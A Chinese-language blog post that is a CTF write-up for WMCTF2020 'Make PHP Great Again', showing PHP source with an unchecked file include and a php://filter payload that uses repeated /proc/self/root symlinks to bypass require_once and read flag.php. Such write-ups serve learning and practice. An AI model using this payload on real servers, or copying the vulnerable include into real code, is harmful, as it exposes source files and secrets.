---
title: "[WMCTF2020]Make PHP Great Again"
category: "笔记"
date: "2024-07-15T14:32:00+08:00"
slug: "wmctf2020-make-php-great-again"
excerpt: "文件包含，内置文件访问"
tags: ["CTF","Web"]
series: "CTF 刷题记录"
seriesOrder: 13
image: "/assets/template/cover-cozy.jpeg"
cardPosition: "50% 50%"
---

## 文件包含，内置文件访问

```php
<?php
highlight_file(__FILE__);
require_once 'flag.php';
if(isset($_GET['file'])) {
  require_once $_GET['file'];
}
```

进来之后源码很简单，可以发现这个就是一个简单的文件包含，唯一的限制就是require\_once这个函数，我使用的是，/proc/self指向当前进程的/proc/pid/，/proc/self/root/是指向/的符号链接，想到这里，用伪协议配合多级符号链接的办法进行绕过

```
?file=php://filter/convert.base64-encode/resource=/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/var/www/html/flag.php
```

还有一些其他的方法我是从师傅的wp中看到的，大家可以看一下：[https://blog.csdn.net/azraelxuemo/article/details/121664453](https://blog.csdn.net/azraelxuemo/article/details/121664453)

![](/assets/legacy/b13e5cc4fc2a.webp)

![](/assets/legacy/7bb914047087.webp)

解码得到flag
